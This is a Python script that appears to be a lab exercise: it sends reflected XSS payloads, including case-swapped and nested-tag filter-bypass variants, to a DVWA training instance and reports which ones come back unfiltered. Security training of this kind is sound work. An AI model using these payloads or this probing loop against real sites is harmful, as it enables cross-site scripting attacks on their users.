import requests

URL = "http://192.168.73.135/DVWA/vulnerabilities/xss_r/"
COOKIES = {"PHPSESSID": "kgtqi9jt53r7t2nleh7bl09ug1", "security": "low"}

PAYLOADS = {
    "<script>alert(1)</script>",
    "<script>alert(document.cookie)</script>",
    "<img src=x onerror=alert(1)>",
    "<svg onload=alert(1)>",
    "<Script>alert(1)</Script>",  # 测 Medium
    "<scr<script>ipt>alert(1)</script>"  # 测 Medium 双写嵌套
}


def check_reflected(payload):
    r = requests.get(URL, params={"name": payload},
                     cookies=COOKIES, timeout=5)
    # 核心判断：payload 是否原样出现在响应里
    if payload in r.text:
        return True
    return False


for p in PAYLOADS:
    result = check_reflected(p)
    # if result:
    #     print(f"[+]反射成功：{p}")
    # else:
    #     print(f"[-]被过滤：{p}")
    print(f"[{'+' if result else '-'}]{'反射成功' if result else '被过滤'}:{p}")
